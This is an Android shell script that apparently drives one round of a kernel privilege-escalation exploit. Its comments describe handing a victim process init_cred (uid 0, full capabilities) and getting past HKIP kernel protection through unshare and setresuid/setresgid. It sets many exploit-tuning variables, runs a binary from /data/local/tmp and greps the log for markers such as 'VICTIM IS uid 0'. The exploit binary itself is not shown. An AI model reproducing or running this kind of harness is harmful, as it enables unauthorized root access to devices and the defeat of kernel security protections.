#!/system/bin/sh
# Round 93: U -> cred swap -> S (commit).  unshare lights the HKIP uid bit, the
# swap hands the victim init_cred (uid 0 + full caps), and the follow-up
# setresgid/setresuid commit lights the gid bit through hkip_update_xid_root().
BIN=/data/local/tmp/glkMG
LOG=/data/local/tmp/l5_r93.log
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_GID_COMMIT=1
export GLK_SIGKICK=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round93 verdicts ==="
grep -a "L5 unshare:" $LOG
grep -a "L5 gid commit:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG
